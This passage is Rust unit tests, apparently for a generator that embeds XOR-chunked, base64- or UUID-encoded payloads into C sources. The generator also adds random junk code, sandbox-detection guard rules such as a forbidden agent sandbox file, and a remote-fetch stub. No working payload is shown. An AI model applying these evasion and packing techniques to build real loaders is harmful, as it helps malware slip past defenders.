        for allow_rev in [false, true] {
            for len in [1usize, 64, 200, 1024] {
                let data: Vec<u8> = (0..len).map(|_| (rand_u64() & 0xff) as u8).collect();
                let plans = plan_chunks(&data, allow_rev);
                assert!(!plans.is_empty(), "至少应有一个块 len={len}");
                let mut out = Vec::with_capacity(len);
                for p in &plans {
                    assert_ne!(p.key, 0, "块密钥不能为 0");
                    let mut seg = p.enc.clone();
                    if p.rev {
                        seg.reverse();
                    }
                    for b in seg.iter_mut() {
                        *b ^= p.key;
                    }
                    out.extend_from_slice(&seg);
                }
                assert_eq!(out.len(), len, "allow_rev={allow_rev} len={len}");
                assert_eq!(out, data, "allow_rev={allow_rev} len={len}");
            }
        }
    }

    /* ---- C 转义 ---- */

    #[test]
    fn c_escape_neutralizes_quote_and_backslash() {
        // 这两个字符会直接掐断 C 字符串字面量，必须转义
        assert_eq!(c_escape("a\"b"), "a\\\"b");
        assert_eq!(c_escape("a\\b"), "a\\\\b");
        assert_eq!(c_escape("plain"), "plain");
    }

    #[test]
    fn c_escape_has_no_raw_control_chars() {
        let nasty: String = (0u8..=31).map(|b| b as char).collect();
        let e = c_escape(&nasty);
        for b in e.bytes() {
            assert!(b == b'\\' || (0x20..=0x7e).contains(&b), "残留控制字符: {b}");
        }
    }

    #[test]
    fn escaped_payload_src_is_single_line_per_part() {
        // gen_parts_c 输出的每个元素都必须是合法的 C 字面量内容：
        // 不含裸引号、不含裸反斜杠结尾
        let payload: Vec<u8> = (0..512).map(|_| (rand_u64() & 0xff) as u8).collect();
        let s = b64_encode(&payload);
        let src = gen_parts_c("g_parts", &s);
        for line in src.lines() {
            let t = line.trim();
            if !t.starts_with('"') {
                continue;
            }
            let inner = t.trim_start_matches('"').trim_end_matches("\",");
            assert!(!inner.contains('"'), "字面量里出现裸引号: {t}");
            assert!(!inner.ends_with('\\'), "字面量以裸反斜杠结尾: {t}");
        }
    }

    /* ---- 垃圾翻译单元 ---- */

    #[test]
    fn random_tu_is_well_formed() {
        let s = gen_random_tu();
        assert!(s.contains("g_junk_sink"));
        assert!(s.contains("static JInit g_jinit;"));
        // 大括号必须配平，否则整个翻译单元编译不过
        let open = s.bytes().filter(|&b| b == b'{').count();
        let close = s.bytes().filter(|&b| b == b'}').count();
        assert_eq!(open, close, "大括号不配平");
    }

    #[test]
    fn two_random_tus_differ() {
        let (a, b) = (gen_random_tu(), gen_random_tu());
        assert_ne!(a, b, "两次生成的垃圾代码完全相同 = 没起到随机化作用");
    }

    /* ---- 宏映射 ---- */

    #[test]
    fn every_encoding_emits_a_macro() {
        let data = vec![0x41u8; 64];
        for enc in ["b64", "b32", "chunk", "chunk_r", "raw", "uuid"] {
            let (src, def) = gen_payload_src(&data, 0x5a, enc, None);
            assert!(def.starts_with("ENC_"), "{enc} -> {def}");
            assert!(src.contains("extern \"C\""), "{enc} 未产出任何符号");
            assert!(
                src.contains("g_embed_len") || src.contains("g_embed_uuid_count"),
                "{enc} 缺少长度符号"
            );
        }
    }

    #[test]
    fn guard_src_embeds_path_and_mode() {
        let r = gen_guard_src("license.dat", "require");
        assert!(r.contains("g_guard_rules"), "{r}");
        assert!(r.contains("license.dat"));
        // kind 0 = require
        assert!(r.contains("\"license.dat\", 0,"), "{r}");
        assert!(r.contains("g_guard_rule_n = 1"), "{r}");

        let f = gen_guard_src("C:\\agent\\sandbox.txt", "forbid");
        // 反斜杠必须转义成 \\，否则 C 源码里会变成转义序列
        assert!(f.contains("C:\\\\agent\\\\sandbox.txt"), "{f}");
        // kind 1 = forbid（fallback_mode 生效）
        assert!(f.contains("sandbox.txt\", 1,"), "{f}");

        // 引号注入必须被转义，不能闭合字符串字面量
        let q = gen_guard_src("a\"b", "require");
        assert!(q.contains("\\\""), "{q}");
    }

    #[test]
    fn guard_src_multi_rules_and_kinds() {
        let s = gen_guard_src(
            "license.dat; sandbox.tag:forbid; sha256:app.dll:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef; minsize:notes.pdf:1024",
            "require",
        );
        assert!(s.contains("g_guard_rule_n = 4"), "{s}");
        assert!(s.contains("\"sandbox.tag\", 1,"), "{s}");   // forbid
        assert!(s.contains("\"app.dll\", 2,"), "{s}");        // sha256
        assert!(s.contains("\"notes.pdf\", 3,"), "{s}");      // minsize
        assert!(s.contains("1024"), "{s}");
        assert!(s.contains("0x01,0x23,0x45,0x67,0x89,0xAB,0xCD,0xEF"), "{s}");
    }

    #[test]
    fn guard_src_mode_is_case_insensitive_and_suffix() {
        assert!(gen_guard_src("x:FORBID", "require").contains("\"x\", 1,"));
        assert!(gen_guard_src("x:require", "forbid").contains("\"x\", 0,"));
        // 未知值按 fallback（宁可要求存在，也不要静默放行）
        assert!(gen_guard_src("x", "whatever").contains("\"x\", 0,"));
    }

    #[test]
    fn remote_src_escapes_url() {
        let s = gen_remote_src("http://x/a\"b", 1, Some("c:\\win\\d.dll"));
        assert!(s.contains("http://x/a\\\"b"));
        assert!(s.contains("c:\\\\win\\\\d.dll"));
    }
}
